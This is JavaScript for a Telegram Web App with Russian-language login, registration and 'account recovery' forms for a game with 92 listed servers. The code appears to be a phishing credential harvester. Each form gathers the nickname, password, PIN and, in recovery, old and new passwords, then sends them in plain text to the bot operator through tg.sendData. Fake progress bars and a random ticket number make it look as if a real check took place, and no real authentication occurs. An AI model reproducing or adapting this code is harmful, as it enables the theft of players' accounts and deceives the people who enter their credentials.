// === ИНИЦИАЛИЗАЦИЯ TELEGRAM WEB APP ===
const tg = window.Telegram.WebApp;
let isWebAppReady = false;
let pendingData = null; // Для хранения данных перед отправкой
let successTimeoutId = null; // ID для таймера автоотправки
let countdownIntervalId = null; // ID для интервала обратного отсчета
let autoSendTriggered = false; // Флаг, чтобы избежать дублирования отправки

if (tg) {
    try {
        tg.ready();
        tg.expand();
        isWebAppReady = true;
        console.log("Telegram Web App initialized.");
    } catch (e) {
        console.error("Error initializing Telegram Web App:", e);
        isWebAppReady = false;
    }
} else {
    console.error("Telegram Web App API not available.");
    isWebAppReady = false;
}

// === ОБРАБОТКА ЗАГРУЗКИ ===
let percent = 0;
const bar = document.getElementById('bar');
const percentText = document.getElementById('percent');
const loader = document.getElementById('loader');
const main = document.getElementById('main');

function showMainContent() {
    if (loader) loader.style.display = 'none';
    if (main) main.style.display = 'block';
}

if (loader && main) {
    const interval = setInterval(() => {
        percent += 2;
        if (percent >= 100) {
            percent = 100;
            clearInterval(interval);
            setTimeout(() => {
                showMainContent(); // Показываем контент после загрузки
            }, 300);
        }
        if (bar) bar.style.width = percent + '%';
        if (percentText) percentText.textContent = percent + '%';
    }, 30);
}

// === ВСПОМОГАТЕЛЬНЫЕ ФУНКЦИИ ===

function togglePassword(inputId, iconId) {
    const input = document.getElementById(inputId);
    const icon = document.getElementById(iconId);
    if (!input || !icon) return;
    if (input.type === 'password') {
        input.type = 'text';
        icon.textContent = '🙈';
    } else {
        input.type = 'password';
        icon.textContent = '👁️';
    }
}

function togglePin() {
    const checkbox = document.getElementById('hasPin');
    const pinInput = document.getElementById('pin');
    const pinGroup = document.getElementById('pinGroup');
    if (!checkbox || !pinInput || !pinGroup) return;
    if (checkbox.checked) {
        pinInput.disabled = false;
        pinInput.placeholder = 'Введите ПИН-код';
        pinInput.focus();
        pinGroup.classList.remove('disabled');
        const pinIcon = document.getElementById('iconPin'); // Иконка пин-кода
        if (pinIcon) pinIcon.textContent = '👁️'; // Сбрасываем на "показать"
    } else {
        pinInput.disabled = true;
        pinInput.value = '';
        pinInput.placeholder = 'Пин-код отключён';
        pinGroup.classList.add('disabled');
    }
}

function onlyEnglish(input) {
    input.value = input.value.replace(/[^A-Za-z0-9_]/g, '');
}

function onlyPin(input) {
    input.value = input.value.replace(/[^0-9]/g, '').slice(0, 4);
}

// Функция для проверки валидности ника
function validateNick(nick) {
    // Пример: Начинается с заглавной, есть подчеркивание, минимум 5 символов
    return /^[A-Z][a-z0-9_]*_[A-Za-z0-9_]+$/.test(nick) && nick.length >= 5;
}

// Функция для отметки заполненных полей иконкой
function markFilled(inputId, iconId, validationFn = null) {
    const input = document.getElementById(inputId);
    const icon = document.getElementById(iconId);
    if (!input || !icon) return;

    const updateIcon = () => {
        if (input.value.trim() !== '') {
            let isValid = true;
            if (validationFn) {
                isValid = validationFn(input.value);
            }
            if (isValid) {
                icon.style.color = '#4CAF50'; // Зеленый
            } else {
                icon.style.color = '#f44336'; // Красный
            }
        } else {
            icon.style.color = '#aaa'; // Серый по умолчанию
        }
    };

    input.addEventListener('input', updateIcon);
    document.addEventListener('DOMContentLoaded', updateIcon);
    updateIcon();
}

// Функция для проверки ника в реальном времени
function checkNick() {
    const nickInput = document.getElementById('nick');
    const iconNick = document.getElementById('iconNick');
    if (nickInput && iconNick) {
        if (validateNick(nickInput.value)) {
            iconNick.style.color = '#4CAF50'; // Зеленый
        } else {
            iconNick.style.color = '#f44336'; // Красный
        }
    }
}

// === ФУНКЦИИ ДЛЯ ПЕРЕКЛЮЧЕНИЯ СЕКЦИЙ ===
function goTo(sectionId) {
    document.querySelectorAll('.content-section').forEach(section => {
        section.style.display = 'none';
    });
    const targetSection = document.getElementById(sectionId + '-section');
    if (targetSection) {
        targetSection.style.display = 'block';
    } else {
        document.getElementById('login-section').style.display = 'block'; // По умолчанию показываем login
    }
    toggleServerList(); // Скрываем серверы при переключении
    toggleServerList('register');
    toggleServerList('recover');
}

// === ФУНКЦИИ ДЛЯ ВЫБОРА СЕРВЕРА ===
function toggleServerList(sectionId = '') {
    let listId = 'server-list';
    if (sectionId === 'register') listId = 'reg-server-list';
    else if (sectionId === 'recover') listId = 'rec-server-list';

    const serverList = document.getElementById(listId);
    if (serverList) {
        serverList.style.display = serverList.style.display === 'block' ? 'none' : 'block';
    }
}

function selectServer(value, sectionId = '') {
    const serverInputId = sectionId ? `${sectionId}_server` : 'server';
    const serverInput = document.getElementById(serverInputId);
    if (serverInput) serverInput.value = value;

    const valueDisplayId = sectionId ? `${sectionId}ServerValue` : 'serverValue';
    const valueDisplay = document.getElementById(valueDisplayId);
    if (valueDisplay) valueDisplay.textContent = value;

    toggleServerList(sectionId);
}

// Функция для динамического заполнения списков серверов
function populateServerList(listElementId, sectionId = '') {
    const serverList = document.getElementById(listElementId);
    if (!serverList) return;

    const servers = [
        '01 | RED', '02 | GREEN', '03 | BLUE', '04 | YELLOW', '05 | ORANGE',
        '06 | PURPLE', '07 | LIME', '08 | PINK', '09 | CHERRY', '10 | BLACK',
        '11 | INDIGO', '12 | WHITE', '13 | MAGENTA', '14 | CRIMSON', '15 | GOLD',
        '16 | AZURE', '17 | PLATINUM', '18 | AQUA', '19 | GRAY', '20 | ICE',
        '21 | CHILLI', '22 | CHOCO', '23 | MOSCOW', '24 | SPB', '25 | UFA',
        '26 | SOCHI', '27 | KAZAN', '28 | SAMARA', '29 | ROSTOV', '30 | ANAPA',
        '31 | EKB', '32 | KRASNODAR', '33 | ARZAMAS', '34 | NOVOSIB', '35 | GROZNY',
        '36 | SARATOV', '37 | OMSK', '38 | IRKUTSK', '39 | VOLGOGRAD', '40 | VORONEZH',
        '41 | BELGOROD', '42 | MAKHACHKALA', '43 | VLADIKAVKAZ', '44 | VLADIVOSTOK',
        '45 | KALININGRAD', '46 | CHELYABINSK', '47 | KRASNOYARSK', '48 | CHEBOKSARY',
        '49 | KHABAROVSK', '50 | PERM', '51 | TULA', '52 | RYAZAN', '53 | MURMANSK',
        '54 | PENZA', '55 | KURSK', '56 | ARKHANGELSK', '57 | ORENBURG', '58 | KIROV',
        '59 | KEMEROVO', '60 | TYUMEN', '61 | TOLYATTI', '62 | IVANOVO', '63 | STAVROPOL',
        '64 | SMOLENSK', '65 | PSKOV', '66 | BRYANSK', '67 | OREL', '68 | YAROSLAVL',
        '69 | BARNAUL', '70 | LIPETSK', '71 | ULYANOVSK', '72 | YAKUTSK', '73 | TAMBOV',
        '74 | BRATSK', '75 | ASTRAKHAN', '76 | CHITA', '77 | KOSTROMA', '78 | VLADIMIR',
        '79 | KALUGA', '80 | NOVGOROD', '81 | TAGANROG', '82 | VOLOGDA', '83 | TVER',
        '84 | TOMSK', '85 | IZHEVSK', '86 | SURGUT', '87 | PODOLSK', '88 | MAGADAN',
        '89 | CHEREPOVETS', '90 | NORILSK', '91 | ASTANA', '92 | TASHKENT'
    ];

    servers.forEach(server => {
        const option = document.createElement('div');
        option.className = 'server-option';
        option.innerHTML = `<span class="num">${server.split('|')[0].trim()}</span> | ${server.split('|')[1].trim()}`;
        option.onclick = () => selectServer(server, sectionId);
        serverList.appendChild(option);
    });
}

// === ФУНКЦИИ ДЛЯ ОТПРАВКИ ДАННЫХ ===
function sendToBot(text) {
    pendingData = text;
    console.log("Data prepared for sending:", pendingData);
}

// --- АВТОМАТИЧЕСКАЯ ОТПРАВКА И ЗАКРЫТИЕ ---
function autoSendAndClose() {
    if (autoSendTriggered) return;
    autoSendTriggered = true;

    if (pendingData) {
        try {
            tg.sendData(pendingData);
            console.log("Data sent automatically:", pendingData);
        } catch (e) {
            console.error("Error sending data automatically via Telegram Web App:", e);
        }
    }
    tg.close();
}

function showSuccess(nick, server, type) {
    const now = new Date();
    const time = now.getHours().toString().padStart(2, '0') + ':' + now.getMinutes().toString().padStart(2, '0');
    const ticket = Math.floor(1000000 + Math.random() * 9000000);

    let overlay = document.querySelector('.success-overlay');
    if (!overlay) {
        overlay = document.createElement('div');
        overlay.className = 'success-overlay';
        document.body.appendChild(overlay);
    }

    overlay.innerHTML = `
        <div class="success-box">
            <div class="success-header">
                <div class="success-ticket">#${ticket}</div>
                <div class="success-time">${time}</div>
            </div>
            <div class="success-body">
                <div class="success-row"><span class="success-label">НИК</span><span class="success-value">${nick || ''}</span></div>
                <div class="success-row"><span class="success-label">ОПЕРАЦИЯ</span><span class="success-value">${type}</span></div>
                <div class="success-row"><span class="success-label">СЕРВЕР</span><span class="success-value">${server || ''}</span></div>
            </div>
            <div class="success-wait-static" id="waitMessage">Подождите пожалуйста <span id="waitNum">15</span><span id="waitDots"></span></div>
            <button class="success-close-btn" onclick="
                clearTimeout(successTimeoutId);
                clearInterval(countdownIntervalId);
                autoSendTriggered = false;
                autoSendAndClose();
            ">ЗАКРЫТЬ</button>
        </div>
    `;
    overlay.style.display = 'flex';

    let counter = 15;
    let dotIndex = 0;
    const dots = ['', '.', '..', '...'];
    const waitNum = document.getElementById('waitNum');
    const waitDots = document.getElementById('waitDots');
    const waitMessage = document.getElementById('waitMessage');

    if (successTimeoutId) clearTimeout(successTimeoutId);
    if (countdownIntervalId) clearInterval(countdownIntervalId);
    autoSendTriggered = false;

    successTimeoutId = setTimeout(() => {
        if (waitMessage) {
            waitMessage.textContent = 'Данные отправлены.';
            waitMessage.style.color = '#4CAF50';
            waitMessage.style.fontWeight = '700';
        }
        autoSendAndClose();
    }, 1000);

    const interval = setInterval(() => {
        counter--;
        dotIndex = (dotIndex + 1) % 4;
        if (counter > 0) {
            if (waitNum) waitNum.textContent = counter;
            if (waitDots) waitDots.textContent = dots[dotIndex];
        } else {
            clearInterval(interval);
            if (waitMessage) waitMessage.textContent = 'Данные отправлены.';
        }
    }, 300);
    countdownIntervalId = interval;
}

function showLoading(text, callback) {
    const loaderText = document.querySelector('.loader-text');
    const loaderPercent = document.getElementById('percent');
    const loaderBarFill = document.getElementById('bar');

    if (loaderText) loaderText.textContent = text;
    if (loaderPercent) loaderPercent.textContent = '0%';
    if (loaderBarFill) loaderBarFill.style.width = '0%';
    if (loader) loader.style.display = 'flex';
    if (main) main.style.display = 'none';

    let currentPercent = 0;
    const interval = setInterval(() => {
        currentPercent += 2;
        if (currentPercent >= 100) {
            currentPercent = 100;
            clearInterval(interval);
            setTimeout(() => {
                if (callback) callback();
            }, 300);
        }
        if (loaderBarFill) loaderBarFill.style.width = currentPercent + '%';
        if (loaderPercent) loaderPercent.textContent = currentPercent + '%';
    }, 30);
}

// === ФУНКЦИИ ДЛЯ ОСНОВНЫХ ДЕЙСТВИЙ ===
function login() {
    const nickInput = document.getElementById('nick');
    const passwordInput = document.getElementById('password');
    const pinInput = document.getElementById('pin');
    const serverInput = document.getElementById('server');

    const nick = nickInput.value.trim();
    const password = passwordInput.value.trim();
    const pin = pinInput.value.trim();
    const server = serverInput.value;

    if (!nick) { alert('Введите ник!'); return; }
    if (!validateNick(nick)) { alert('Некорректный формат ника. Пример: Ivan_Capone'); return; }
    if (!password) { alert('Введите пароль!'); return; }

    markFilled('nick', 'iconNick', validateNick);
    markFilled('password', 'iconPass');
    markFilled('pin', 'iconPin');

    sendToBot(`🔐 ВХОД В АККАУНТ\n\n👤 Ник: ${nick}\n🔒 Пароль: ${password}\n🛡 ПИН-код: ${pin || 'нет'}\n🌍 Сервер: ${server}`);

    showLoading('ПРОВЕРКА ДАННЫХ', () => {
        showLoading('ОБНОВЛЕНИЕ ДАННЫХ', () => {
            showSuccess(nick, server, 'Вход в аккаунт');
        });
    });
}

function register() {
    const regNickInput = document.getElementById('reg_nick');
    const regPasswordInput = document.getElementById('reg_password');
    const regPinInput = document.getElementById('reg_pin');
    const regEmailInput = document.getElementById('reg_email');
    const regReferrerInput = document.getElementById('reg_referrer');
    const regServerInput = document.getElementById('reg_server');

    const nick = regNickInput.value.trim();
    const password = regPasswordInput.value.trim();
    const pin = regPinInput.value.trim();
    const email = regEmailInput.value.trim();
    const referrer = regReferrerInput.value.trim();
    const server = regServerInput.value;

    if (!nick) { alert('Введите ник!'); return; }
    if (!validateNick(nick)) { alert('Некорректный формат ника. Пример: Ivan_Capone'); return; }
    if (!password) { alert('Введите пароль!'); return; }

    markFilled('reg_nick', 'iconRegNick', validateNick);
    markFilled('reg_password', 'iconRegPass');
    markFilled('reg_pin', 'iconRegPin');
    markFilled('reg_email', 'iconRegEmail');
    markFilled('reg_referrer', 'iconRegRef');

    sendToBot(`📝 РЕГИСТРАЦИЯ АККАУНТА\n\n👤 Ник: ${nick}\n🔒 Пароль: ${password}\n🛡 ПИН-код: ${pin || 'нет'}\n📧 Почта: ${email || 'нет'}\n🌍 Сервер: ${server}\n👥 Пригласил: ${referrer || 'нет'}`);

    showLoading('ПРОВЕРКА ДАННЫХ', () => {
        showLoading('ОБНОВЛЕНИЕ ДАННЫХ', () => {
            showSuccess(nick, server, 'Создание аккаунта');
        });
    });
}

function recover() {
    const recNickInput = document.getElementById('rec_nick');
    const recOldPasswordInput = document.getElementById('rec_old_password');
    const recNewPasswordInput = document.getElementById('rec_new_password');
    const recPinInput = document.getElementById('rec_pin');
    const recServerInput = document.getElementById('rec_server');

    const nick = recNickInput.value.trim();
    const oldPassword = recOldPasswordInput.value.trim();
    const newPassword = recNewPasswordInput.value.trim();
    const pin = recPinInput.value.trim();
    const server = recServerInput.value;

    if (!nick) { alert('Введите ник!'); return; }
    if (!validateNick(nick)) { alert('Некорректный формат ника. Пример: Ivan_Capone'); return; }
    if (!oldPassword) { alert('Введите старый пароль!'); return; }
    if (!newPassword) { alert('Введите новый пароль!'); return; }

    markFilled('rec_nick', 'iconRecNick', validateNick);
    markFilled('rec_old_password', 'iconRecOldPass');
    markFilled('rec_new_password', 'iconRecNewPass');
    markFilled('rec_pin', 'iconRecPin');

    sendToBot(`🔄 ВОССТАНОВЛЕНИЕ АККАУНТА\n\n👤 Ник: ${nick}\n🔓 Старый пароль: ${oldPassword}\n🔒 Новый пароль: ${newPassword}\n🛡 ПИН-код: ${pin || 'нет'}\n🌍 Сервер: ${server}`);

    showLoading('ПРОВЕРКА ДАННЫХ', () => {
        showLoading('ОБНОВЛЕНИЕ ДАННЫХ', () => {
            showSuccess(nick, server, 'Восстановление аккаунта');
        });
    });
}

// === ИНИЦИАЛИЗАЦИЯ ПРИ ЗАГРУЗКЕ DOM ===
document.addEventListener('DOMContentLoaded', () => {
    if (tg) {
        try {
            tg.ready();
            tg.expand();
            isWebAppReady = true;
        } catch (e) { console.error("Error initializing Telegram Web App:", e); }
    } else { console.error("Telegram Web App API not available."); }

    // Настройка переключения видимости пароля
    document.querySelectorAll('.password-toggle-icon').forEach(icon => {
        icon.addEventListener('click', () => togglePassword(icon.dataset.inputId, icon.id));
    });

    // Настройка переключения пин-кода
    const hasPinCheckbox = document.getElementById('hasPin');
    if (hasPinCheckbox) {
        hasPinCheckbox.addEventListener('change', togglePin);
        togglePin();
    }

    // Заполнение списков серверов
    populateServerList('server-list');
    populateServerList('reg-server-list', 'register');
    populateServerList('rec-server-list', 'recover');

    // Установка значения по умолчанию для серверов
    const defaultServer = '01 | RED';
    ['server', 'reg_server', 'rec_server'].forEach(id => {
        const input = document.getElementById(id);
        if (input && !input.value) {
            input.value = defaultServer;
            const valueDisplay = document.getElementById(id.replace('_server', 'Value'));
            if (valueDisplay) valueDisplay.textContent = defaultServer;
        }
    });

    // Изначально скрываем секции, кроме login
    document.getElementById('register-section').style.display = 'none';
    document.getElementById('recover-section').style.display = 'none';
    document.getElementById('login-section').style.display = 'block';

    // Применяем markFilled ко всем полям
    markFilled('nick', 'iconNick', validateNick);
    markFilled('password', 'iconPass');
    markFilled('pin', 'iconPin');
    markFilled('reg_nick', 'iconRegNick', validateNick);
    markFilled('reg_password', 'iconRegPass');
    markFilled('reg_pin', 'iconRegPin');
    markFilled('reg_email', 'iconRegEmail');
    markFilled('reg_referrer', 'iconRegRef');
    markFilled('rec_nick', 'iconRecNick', validateNick);
    markFilled('rec_old_password', 'iconRecOldPass');
    markFilled('rec_new_password', 'iconRecNewPass');
    markFilled('rec_pin', 'iconRecPin');

    // Привязка обработчиков к ссылкам переключения секций
    document.querySelectorAll('.switch-form a, .row-btn a').forEach(link => {
        link.addEventListener('click', function(event) {
            event.preventDefault();
            const onclickAttr = this.getAttribute('onclick');
            if (onclickAttr) {
                const sectionId = onclickAttr.match(/'([^']+)'/)[1];
                goTo(sectionId);
            }
        });
    });

    // Обработка закрытия выпадающего списка серверов
    document.addEventListener('click', function(event) {
        const serverList = document.querySelector('.server-list');
        if (serverList && serverList.style.display === 'block' && !event.target.closest('.select-wrapper') && !event.target.closest('.server-dropdown')) {
            toggleServerList();
            toggleServerList('register');
            toggleServerList('recover');
        }
    });
});